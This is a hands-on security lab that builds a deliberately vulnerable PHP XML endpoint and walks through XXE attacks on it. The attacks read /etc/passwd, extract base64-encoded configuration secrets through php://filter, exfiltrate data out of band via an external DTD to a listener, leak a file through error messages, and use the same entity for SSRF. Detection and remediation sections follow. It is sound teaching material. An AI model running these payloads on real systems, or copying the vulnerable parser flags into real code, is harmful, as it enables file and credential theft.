# Lab: XXE File Disclosure

Build a thirty-line XML endpoint that makes one flag's worth of mistake, then read the server's filesystem through it — first in the response, then through an error message, then out of band when the response tells you nothing at all.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. The listener in
> steps 5 and 6 is bound to a Docker bridge address that only your own containers can reach. Never
> point an out-of-band XXE payload at a collaborator server you do not control, and never at a
> target without written authorisation — an out-of-band probe exfiltrates real data by design.

**Module:** Serialization-and-Templating · **Target:** self-built PHP 8.2.33 endpoint (`php:8.2-cli`, libxml2 2.9.14) · **Difficulty:** Intermediate · **Time:** ~60 min · **OWASP:** A05:2021

> [!info] Provenance — this lab was executed
> The target is thirty lines of PHP printed in full below, so the lab is reproducible on any host
> with Docker and needs no heavyweight application. Every response body, warning, attacker-side log
> line and flag-comparison table was captured on the authoring host against
> `php:8.2-cli` (PHP 8.2.33, `LIBXML_DOTTED_VERSION` 2.9.14) bound to `127.0.0.1:8082`. Container
> hostnames and IP addresses in the captured output are specific to that run.

## Objective

Read a file the application never intended to expose, using nothing but the XML document you were
already allowed to submit. You will do it four ways and understand why each exists: the entity value
returned directly in the response, the application's own source code base64-encoded through a PHP
stream wrapper, a file's contents smuggled out inside a parser *error message*, and — the case that
matters in the real world — a fully blind endpoint whose data you collect on a listener you control.
The proof is the contents of `/etc/passwd` inside a `<productId>` element, and the string
`S3cr3t-app-passw0rd` recovered from a PHP file that is never served.

## Prerequisites

Knowledge:

- XML document type definitions: what an internal subset is, the difference between a general entity
  (`&x;`) and a parameter entity (`%x;`), and what `SYSTEM` means. See
  [[XML-eXternal-entity(XXE)-Injection]].
- PHP stream wrappers, particularly `php://filter` — see
  [[PHP-Wrappers-for-Local-File-Inclusion-Exploitation]]. Step 4 does not work without them.
- Why a server making an outbound request on your behalf is itself a finding —
  [[Server-Side-Request-Forgery]] and [[Blind-SSRF]].

Tooling:

- Docker, `curl`, `python3`, `base64`.
- **Not required:** Burp Suite or Burp **Collaborator**. Collaborator is the professional way to
  catch the out-of-band interaction in step 5 and is documented in [[Burp-Collaborator]]; it is not
  installed on the authoring host, so this lab runs `python3 -m http.server` on the Docker bridge
  instead. That is strictly better for learning, because you can read the raw request log and see
  exactly what the parser sent.
- **Not required:** an XXE scanner. Every payload here is short enough to type.

## Environment Setup

Check the ports first — the lab needs two, one for the target and one for the listener:

```bash
ss -tlnp | grep -E ':(8082|9001)\b' || echo 'both free'
```

Write the vulnerable endpoint. This is the entire target:

```php
<?php
// xxe-lab — deliberately vulnerable XML endpoint. Local use only.
header('Content-Type: application/xml; charset=utf-8');

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    echo "<help>POST an XML document: &lt;stockCheck&gt;&lt;productId&gt;1&lt;/productId&gt;&lt;/stockCheck&gt;</help>\n";
    exit;
}

$body = file_get_contents('php://input');

// VULNERABLE: LIBXML_NOENT turns entity substitution back on, so external
// entities declared in the document are resolved and expanded.
$doc = simplexml_load_string($body, 'SimpleXMLElement', LIBXML_NOENT | LIBXML_DTDLOAD);

if ($doc === false) {
    http_response_code(400);
    echo "<error>malformed XML</error>\n";
    exit;
}

$id = (string) $doc->productId;
echo "<stockCheckResult><productId>" . $id . "</productId><stock>42</stock></stockCheckResult>\n";
```

And a configuration file to steal, standing in for the one every real application has:

```php
<?php
// Application configuration — the file an attacker actually wants.
define('DB_DSN',  'mysql:host=db;dbname=shop');
define('DB_USER', 'shop_app');
define('DB_PASS', 'S3cr3t-app-passw0rd');
define('API_KEY', 'sk_live_9f2b7c41a8de4d0e');
```

```bash
mkdir -p /tmp/awast-labs/xxe-lab
cd /tmp/awast-labs/xxe-lab
# save the two blocks above as index.php and secrets.php, then:

docker run -d --name xxe-lab \
  -v /tmp/awast-labs/xxe-lab:/app -w /app \
  -p 127.0.0.1:8082:80 \
  php:8.2-cli php -S 0.0.0.0:80
sleep 2
curl -s http://127.0.0.1:8082/
```

```text
<help>POST an XML document: &lt;stockCheck&gt;&lt;productId&gt;1&lt;/productId&gt;&lt;/stockCheck&gt;</help>
```

The target is up. Confirm the versions it is running, because XXE behaviour is entirely a property
of the parser build and the flags it is given:

```bash
docker exec xxe-lab php -r 'echo PHP_VERSION, " libxml ", LIBXML_DOTTED_VERSION, "\n";'
```

```text
8.2.33 libxml 2.9.14
```

> [!important] The vulnerability is one constant
> Since libxml2 2.9.0, entity substitution is **off by default**, which is why PHP applications
> written after roughly 2013 are usually not vulnerable unless someone re-enabled it. `LIBXML_NOENT`
> is that switch. The endpoint above is realistic precisely because the flag is the kind of thing a
> developer adds to make a legacy document parse and never removes.

## Walkthrough

### 1. Establish the baseline

Send the request the endpoint expects, so you know what "normal" looks like:

```http
POST / HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/xml
Content-Length: 69

<?xml version="1.0"?><stockCheck><productId>1</productId></stockCheck>
```

```bash
curl -s -X POST -H 'Content-Type: application/xml' \
  -d '<?xml version="1.0"?><stockCheck><productId>1</productId></stockCheck>' \
  http://127.0.0.1:8082/
```

```text
<stockCheckResult><productId>1</productId><stock>42</stock></stockCheckResult>
```

Two properties make this endpoint testable, and you should look for both in a real target before
spending time on payloads: the submitted value is **echoed back** in the response, and the parser
accepts a full document rather than a fragment — so it will read a `<!DOCTYPE>` if you send one.

### 2. Probe for entity expansion with a harmless internal entity

Do not lead with `file:///etc/passwd`. Ask a smaller question first: does the parser expand entities
at all? An entity defined entirely inside the document tests that without touching the filesystem or
the network, so it is safe to send against a production system under test.

```http
POST / HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE stockCheck [ <!ENTITY probe "expanded"> ]>
<stockCheck><productId>&probe;</productId></stockCheck>
```

If the response contains `expanded`, the parser is substituting entities and the external-entity
test is worth running. If it contains the literal `&probe;`, or the request fails, entity
substitution is off and there is nothing here — record the negative and move on.

### 3. Read a file

```http
POST / HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

```bash
curl -s -X POST -H 'Content-Type: application/xml' --data-binary @- http://127.0.0.1:8082/ <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
EOF
```

The captured response, truncated after the first lines:

```text
<stockCheckResult><productId>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
…
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
</productId><stock>42</stock></stockCheckResult>
```

Arbitrary local file read, in one request, with no authentication. Two mechanics are worth being
precise about:

- **`SYSTEM` takes a URI, not a path.** `file://` is one scheme among several the parser supports,
  which is why step 6 can point the same construct at `http://` and turn a file read into SSRF.
- **The entity is expanded where it is referenced**, so its contents land inside the element and
  come back through whatever the application does with that element. If the application had
  validated `productId` as an integer *before* parsing, nothing would have changed — the expansion
  happens in the parser, before your validation code ever sees a value. This is the single most
  common misunderstanding about XXE.

`/etc/passwd` is a proof of concept, not an objective. It is world-readable everywhere and
unmistakable in a response, which is exactly what a demonstration needs.

Note the limits you will hit immediately on real targets. A file containing a `<`, an `&`, or the
sequence `]]>` will break the parse, so binary files and most XML/HTML files come back as errors
rather than content. That constraint is what step 4 exists to solve.

### 4. Extract the application's source through `php://filter`

Point the entity at the application's own configuration and you get an error, because that file is
PHP source and PHP source contains characters XML will not accept. Wrap it in a stream filter that
base64-encodes the bytes first, and every character becomes XML-safe:

```http
POST / HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/app/secrets.php">
]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

```text
<stockCheckResult><productId>PD9waHAKLy8gQXBwbGljYXRpb24gY29uZmlndXJhdGlvbiDigJQgdGhlIGZpbGUgYW4gYXR0YWNrZXIgYWN0dWFsbHkgd2FudHMuCmRlZmluZSgnREJfRFNOJywgICdteXNxbDpob3N0PWRiO2RibmFtZT1zaG9wJyk7CmRlZmluZSgnREJfVVNFUicsICdzaG9wX2FwcCcpOwpkZWZpbmUoJ0RCX1BBU1MnLCAnUzNjcjN0LWFwcC1wYXNzdzByZCcpOwpkZWZpbmUoJ0FQSV9LRVknLCAnc2tfbGl2ZV85ZjJiN2M0MWE4ZGU0ZDBlJyk7Cg==</productId><stock>42</stock></stockCheckResult>
```

```bash
echo 'PD9waHAKLy8gQXBwb…' | base64 -d
```

```text
<?php
// Application configuration — the file an attacker actually wants.
define('DB_DSN',  'mysql:host=db;dbname=shop');
define('DB_USER', 'shop_app');
define('DB_PASS', 'S3cr3t-app-passw0rd');
define('API_KEY', 'sk_live_9f2b7c41a8de4d0e');
```

Database credentials and a live-looking API key, from an endpoint whose stated job is checking stock
levels. This is the move that converts an XXE finding from "information disclosure" into whatever
those credentials reach.

The wrapper is PHP-specific — this exact payload does nothing against a Java or .NET parser. The
*idea* transfers: find an encoding layer between the file and the XML document. Java parsers, for
example, historically supported the `jar:` scheme, and .NET has its own set.

### 5. Blind XXE — exfiltrate out of band

Real vulnerable endpoints usually do not echo your input back. Assume this one returns only
`<ok/>`: the entity is still expanded, you simply cannot see the result. The answer is to make the
*parser* send the data to you.

This requires parameter entities. A general entity (`&x;`) may only appear in the document body; a
parameter entity (`%x;`) is used inside the DTD, which is where you need to be in order to build a
new entity *whose URI contains the file you read*. libxml2 will not let you do that nesting in the
internal subset, so the payload is split: a one-line document that pulls in an external DTD, and the
DTD — hosted by you — that does the work.

Start a listener the target container can reach. Docker's default bridge gateway is `172.17.0.1`
from inside a container on that network; confirm yours:

```bash
ip -4 addr show docker0 | grep -oP 'inet \K[0-9.]+'
```

```text
172.17.0.1
```

```dtd
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/app/secrets.php">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://172.17.0.1:9001/leak?d=%file;'>">
%eval;
%exfil;
```

Line by line: `%file` reads the target and base64-encodes it. `%eval` is a *string* containing the
text of another entity declaration — `&#x25;` is a numeric character reference for `%`, needed
because a literal `%` inside an entity value would be interpreted immediately. Referencing `%eval;`
declares `%exfil`, whose system identifier now has the file's base64 embedded in its query string.
Referencing `%exfil;` makes the parser fetch that URL, and the fetch is the exfiltration.

```bash
mkdir -p /tmp/awast-labs/attacker && cd /tmp/awast-labs/attacker
# save the DTD above as evil.dtd
python3 -m http.server 9001 --bind 0.0.0.0
```

```http
POST / HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY % xxe SYSTEM "http://172.17.0.1:9001/evil.dtd"> %xxe; ]>
<stockCheck><productId>1</productId></stockCheck>
```

The application's response is uninteresting — it returns the same `<stock>42</stock>` as always. The
listener log is where the data is:

```text
172.17.0.4 - - [20/Aug/2026 21:01:32] "GET /evil.dtd HTTP/1.1" 200 -
172.17.0.4 - - [20/Aug/2026 21:01:32] code 404, message File not found
172.17.0.4 - - [20/Aug/2026 21:01:32] "GET /leak?d=PD9waHAKLy8gQXBwbGljYXRpb24gY29uZmlndXJhdGlvbiDigJQgdGhlIGZpbGUgYW4gYXR0YWNrZXIgYWN0dWFsbHkgd2FudHMuCmRlZmluZSgnREJfRFNOJywgICdteXNxbDpob3N0PWRiO2RibmFtZT1zaG9wJyk7CmRlZmluZSgnREJfVVNFUicsICdzaG9wX2FwcCcpOwpkZWZpbmUoJ0RCX1BBU1MnLCAnUzNjcjN0LWFwcC1wYXNzdzByZCcpOwpkZWZpbmUoJ0FQSV9LRVknLCAnc2tfbGl2ZV85ZjJiN2M0MWE4ZGU0ZDBlJyk7Cg== HTTP/1.1" 404 -
```

The 404 is irrelevant — the request itself carried the payload, which is the whole technique. Two
requests arrive: the DTD fetch, which is your detection signal in a real assessment even when the
second never comes, and the leak.

The practical constraints, because they decide whether this works on a real target:

- **Outbound network access.** No egress, no exfiltration; fall back to step 6.
- **URL length.** Query strings are truncated by proxies and servers well before a large file fits.
  Read files in chunks, or use a protocol without that limit — `ftp://` is the classic choice
  because it has no comparable length ceiling.
- **Newlines break the URI.** Base64-encoding the file, as here, avoids that; it also solves the
  `<` and `&` problem from step 3.
- **The parser must fetch external DTDs.** In this build, `LIBXML_NOENT` alone was enough for step 3,
  but the external-DTD fetch in this step needs `LIBXML_DTDLOAD` as well.

### 6. Blind XXE — exfiltrate through an error message

When there is no egress at all, the remaining channel is the application's own error handling. Point
the second-stage entity at a path that cannot exist, with the file's contents embedded in it: the
parser reports the failure, and the failure message contains what you read.

```dtd
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%err;
```

```bash
curl -s -X POST -H 'Content-Type: application/xml' --data-binary @- http://127.0.0.1:8082/ <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE s [ <!ENTITY % xxe SYSTEM "http://172.17.0.1:9001/error.dtd"> %xxe; ]>
<s><productId>1</productId></s>
EOF
```

```text
<br />
<b>Warning</b>:  simplexml_load_string(): http://172.17.0.1:9001/error.dtd:3: parser error : Invalid URI: file:///nonexistent/0ce385021c97 in <b>/app/index.php</b> on line <b>14</b><br />
```

`0ce385021c97` is the container's hostname, read out of `/etc/hostname` and returned inside a parser
error. Note the honest limitation of this demonstration: the PHP development server runs with
`display_errors` on, which is why the warning reached the response body at all. On a production
build with `display_errors = Off` this channel is closed and you are back to step 5 — but a great
many applications return a parser error to the client deliberately, as a "helpful" validation
message, and that is enough. See [[Debug-and-Error-Leakage]].

This technique is also limited to short files: the error message is truncated, and a multi-line file
will usually break the URI before it is reported.

### 7. The same primitive as SSRF

Change the scheme and the same entity reaches the network instead of the disk:

```bash
curl -s -X POST -H 'Content-Type: application/xml' --data-binary @- http://127.0.0.1:8082/ <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE s [ <!ENTITY xxe SYSTEM "http://172.17.0.1:9001/internal-only"> ]>
<s><productId>&xxe;</productId></s>
EOF
```

```text
172.17.0.4 - - [20/Aug/2026 21:01:45] "GET /internal-only HTTP/1.1" 404 -
```

The request arrived from the *target's* address, not yours. That is server-side request forgery with
an XML document as the delivery mechanism, and everything in [[Server-Side-Request-Forgery]] applies
from here — internal services, cloud instance metadata, and ports the parser will speak to that a
browser would refuse. [[Lab-SSRF-and-Cloud-Metadata]] takes that chain to its conclusion.

Also in this family, and deliberately **not** demonstrated here: entity expansion denial of service,
where nested entities expand exponentially and exhaust memory. See [[Billion-Laughs-Attack]] for the
mechanism. Do not fire it at a shared host; it does exactly what it says.

### 8. Fix it and re-test

The correct fix is to stop expanding entities, which means removing one constant:

```php
$doc = simplexml_load_string($body, 'SimpleXMLElement');   // no LIBXML_NOENT
```

```bash
curl -s -X POST --data-binary @- http://127.0.0.1:8082/nonoent.php <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE s [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
EOF
```

```text
<stockCheckResult><productId></productId><stock>42</stock></stockCheckResult>
```

The document still parses. The entity is simply never expanded, so the element is empty and no file
is read. It is worth mapping the flags exactly, because "which flag caused this" is the first
question a developer will ask. Captured on PHP 8.2.33 / libxml2 2.9.14, reading `/etc/hostname`
through an entity in the internal subset:

| Flags passed to `simplexml_load_string` | Result |
| --- | --- |
| *(none)* | `''` — entity left unexpanded |
| `LIBXML_NOENT` | `'0ce385021c97'` — **file read** |
| `LIBXML_DTDLOAD` | `''` — entity left unexpanded |
| `LIBXML_NOENT \| LIBXML_DTDLOAD` | `'0ce385021c97'` — **file read** |

`LIBXML_NOENT` alone is sufficient for the vulnerability; `LIBXML_DTDLOAD` alone is not. The
external-DTD payload in step 5 needs both, because it must fetch a DTD *and* expand what it defines.

Belt and braces, reject the construct outright before parsing:

```php
if (preg_match('/<!DOCTYPE/i', $body)) {
    http_response_code(400);
    echo "<error>DOCTYPE declarations are not accepted</error>\n";
    exit;
}
```

```bash
curl -s -X POST --data-binary @- http://127.0.0.1:8082/fixed.php <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE s [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<s><productId>&xxe;</productId></s>
EOF
```

```text
<error>DOCTYPE declarations are not accepted</error>
```

```bash
curl -s -X POST --data-binary '<?xml version="1.0"?><s><productId>7</productId></s>' \
  http://127.0.0.1:8082/fixed.php
```

```text
<stockCheckResult><productId>7</productId><stock>42</stock></stockCheckResult>
```

Legitimate documents are unaffected. Note that the regex is a *secondary* control — it would be
bypassable on its own by encoding tricks or an unusual document encoding, which is exactly why it
sits behind a parser that no longer expands entities rather than in front of one that does.

## Expected Result

> [!success] Proof of exploitation
> A POST containing `<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>` returns
> the server's user database inside the `<productId>` element, beginning
> `root:x:0:0:root:/root:/bin/bash`. The same request with the entity pointed at
> `php://filter/convert.base64-encode/resource=/app/secrets.php` returns base64 that decodes to the
> application's configuration, containing `define('DB_PASS', 'S3cr3t-app-passw0rd');`. Against the
> blind variant, the attacker's listener records
> `"GET /leak?d=PD9waHAK… HTTP/1.1"` — the same file, delivered by the target itself.

## Detection

| Source | Signal |
| --- | --- |
| Web server access log | Nearly blind. The payload is in a POST body, so all that appears is `"POST / HTTP/1.1" 200` — indistinguishable from a legitimate stock check. Detection built on the access log alone will not see this attack. |
| Request body inspection (WAF or reverse proxy) | The realistic control. `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`, `PUBLIC` and `php://filter` in an XML body are all high-signal, and legitimate client-submitted XML almost never carries a DOCTYPE. Normalise the encoding first — UTF-16 and unusual `encoding=` declarations are the standard evasions. |
| Application / PHP error log | Strong for the failed attempts, which come first. Failed entity resolution logs `failed to open stream` or `Invalid URI` with the path attempted, and a run of those walking the filesystem is unambiguous reconnaissance. In this run the parser errors were also visible in the *response*, which is a separate finding. |
| **Outbound** network telemetry | The best signal for the blind cases, and the one most teams do not collect. An application server making an unexpected HTTP or FTP request — especially to an external address, especially with a long base64 query string — is the exfiltration itself. Egress filtering turns this from a detection into a prevention. |
| DNS resolver logs | Where HTTP egress is blocked, attackers move the channel to DNS. Long, high-entropy subdomain labels under a single parent domain are the tell; a resolver log is often the only place a fully blind XXE ever appears. |
| File access auditing | The application user opening `/etc/passwd`, `/etc/hostname`, `/proc/self/environ` or its own configuration files is not normal behaviour. `auditd` rules scoped to the service account are cheap and precise. |

What a defender would **not** see: the contents of what was read. None of the exfiltrated data
appears in any log the target owns — the base64 in step 5 exists only in the *attacker's* log. When
you write this finding up, that asymmetry is the point: the victim can prove a request was made and
usually cannot prove what left.

## Remediation

```php
<?php
// Corrected implementation.
//
// 1. Do not enable entity substitution. Omitting LIBXML_NOENT is the fix;
//    libxml2 >= 2.9.0 leaves it off by default and PHP inherits that.
// 2. Reject DTDs outright — a client-submitted document has no legitimate need
//    for one — and cap the size before the parser sees it.
// 3. Turn libxml errors into your own generic message; never return a parser
//    error to the client.

const MAX_XML_BYTES = 64 * 1024;

$body = file_get_contents('php://input', false, null, 0, MAX_XML_BYTES + 1);

if (strlen($body) > MAX_XML_BYTES || preg_match('/<!DOCTYPE/i', $body)) {
    http_response_code(400);
    exit('<error>rejected</error>');
}

libxml_use_internal_errors(true);                 // errors go to your log, not the client
$doc = simplexml_load_string($body);              // no LIBXML_NOENT, no LIBXML_DTDLOAD

if ($doc === false) {
    error_log('xml parse failure: ' . json_encode(array_map(
        static fn($e) => trim($e->message), libxml_get_errors()
    )));
    libxml_clear_errors();
    http_response_code(400);
    exit('<error>rejected</error>');
}

// Validate the value you actually wanted, as its actual type.
$id = filter_var((string) $doc->productId, FILTER_VALIDATE_INT);
if ($id === false) { http_response_code(400); exit('<error>rejected</error>'); }
```

Defence in depth, in priority order:

1. **Disable DTD processing entirely** in the parser. Every mainstream stack has a documented way:
   in PHP, do not pass `LIBXML_NOENT` or `LIBXML_DTDLOAD`; in Java,
   `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`; in .NET, set
   `XmlReaderSettings.DtdProcessing = DtdProcessing.Prohibit`; in Python, use `defusedxml`. The
   OWASP XXE Prevention Cheat Sheet lists the exact incantation per parser and is the reference to
   follow rather than memory.
2. **Do not accept XML from clients if you do not need it.** A JSON endpoint has no entity
   mechanism. Where XML is unavoidable — SAML, SOAP, document uploads, XML-RPC — it is the *legacy*
   surfaces that carry this bug, so audit those first.
3. **Block egress from application servers by default.** This is what turns a critical blind XXE
   into a nuisance, and it protects against SSRF and callback-based deserialization at the same
   time.
4. **Never return parser errors to the client.** Step 6 is an entire exfiltration channel built out
   of a helpful error message.
5. **Cap document size and nesting depth** to bound entity-expansion denial of service, and prefer a
   streaming parser for large documents.
6. **Run the parsing service with the least filesystem access it can do its job with** — a
   read-only root filesystem and no credentials on disk means a successful read returns nothing of
   value.

The tempting-but-wrong fix is a **blocklist on the string `<!ENTITY`**. It misses `<!DOCTYPE … SYSTEM
"http://…">` with the entities declared in the external subset, misses UTF-16 and other encodings
the parser accepts and the filter does not decode, and misses parameter entities entirely. Configure
the parser; do not pattern-match the document.

## Cleanup

```bash
docker rm -f xxe-lab
# stop the python listener with Ctrl-C, then:
rm -rf /tmp/awast-labs/xxe-lab /tmp/awast-labs/attacker
```

The listener log now contains the exfiltrated configuration file in base64, including a
password-shaped string. Delete it. If you adapted the payloads against any other target, remember
that the DTD you hosted is a record of what you attempted and belongs in your engagement notes, not
on a public web root.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `<error>malformed XML</error>` | The document did not parse — often an unescaped `&` or `<` in a file you read | Use the `php://filter` base64 form from step 4 |
| `<productId></productId>` with no content | Entity substitution is off | Confirm the target is `index.php` (which passes `LIBXML_NOENT`) and not `nonoent.php` |
| Step 5 produces no listener hits | The container cannot reach your host | Re-read the bridge address with `ip -4 addr show docker0`; do not use `127.0.0.1`, which inside a container means the container |
| Only `/evil.dtd` is fetched, never `/leak` | The nested parameter entity did not build — usually a literal `%` where `&#x25;` was needed | Copy the DTD verbatim; check the file is being served with the exact bytes you wrote |
| Step 6 shows no error in the response | `display_errors` is off | Expected on a production build; this channel is simply unavailable — use step 5 |
| `docker: port is already allocated` | 8082 or 9001 is in use | Pick free ports and update every URL in the payloads, including the ones inside the DTD |
| Payload works with `curl` but not from a browser console | The browser will not send a custom `Content-Type` cross-origin without a preflight | Test XML endpoints with a raw HTTP client, not a browser |

## References

- [PHP Manual — `simplexml_load_string`](https://www.php.net/manual/en/function.simplexml-load-string.php) and [libxml constants](https://www.php.net/manual/en/libxml.constants.php) — the `LIBXML_NOENT` and `LIBXML_DTDLOAD` flags the flag table measures.
- [PHP Manual — Supported protocols and wrappers](https://www.php.net/manual/en/wrappers.php) — `php://filter`, used in steps 4 and 5.
- [W3C — Extensible Markup Language (XML) 1.0, §4 Physical Structures](https://www.w3.org/TR/xml/#sec-physical-struct) — the specification for general and parameter entities, and for `SYSTEM` identifiers.
- [OWASP Cheat Sheet Series — XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html) — per-parser hardening, quoted in the Remediation section.
- [OWASP Web Security Testing Guide — Testing for XML Injection](https://owasp.org/www-project-web-security-testing-guide/) — the methodology this walkthrough follows.
- [CWE-611: Improper Restriction of XML External Entity Reference](https://cwe.mitre.org/data/definitions/611.html) — MITRE maps this weakness to OWASP Top Ten 2021 category A05:2021 Security Misconfiguration.
- [CWE-776: Improper Restriction of Recursive Entity References in DTDs](https://cwe.mitre.org/data/definitions/776.html) — the entity-expansion denial of service referenced in step 7.

## Related

- [[XML-eXternal-entity(XXE)-Injection]] — the technique note this lab puts into practice.
- [[Lab-Exploiting-XXE-using-External-entities]] — the same primitive against a hosted lab target.
- [[Lab-Blind-XXE-with-out-of-band-interaction]] — the out-of-band case in its minimal form.
- [[Lab-Blind-XXE-with-out-of-band-interaction-via-XML-parameter-entities]] — the parameter-entity construction used in step 5.
- [[Lab-Exploiting-blind-XXE-to-exfiltrate-data-using-a-malicious-external-DTD]] — the hosted-DTD variant.
- [[Lab-Exploiting-blind-XXE-to-retrieve-data-via-error-messages]] — the error channel of step 6.
- [[Lab-Exploiting-XXE-to-perform-SSRF-attacks]] — where step 7 leads.
- [[Billion-Laughs-Attack]] — the denial-of-service member of this family, deliberately not run here.
- [[PHP-Wrappers-for-Local-File-Inclusion-Exploitation]] — the wrapper catalogue behind step 4.
- [[Server-Side-Request-Forgery]] and [[Blind-SSRF]] — the class step 7 belongs to.
- [[Lab-SSRF-and-Cloud-Metadata]] — the full chain from an outbound request to credentials.
- [[Debug-and-Error-Leakage]] — why step 6 works at all.
- [[Burp-Collaborator]] — the professional tool for catching out-of-band interactions.
- [[SAML-Signature-Wrapping]] — the other place XML parsers make security decisions, and get them wrong.
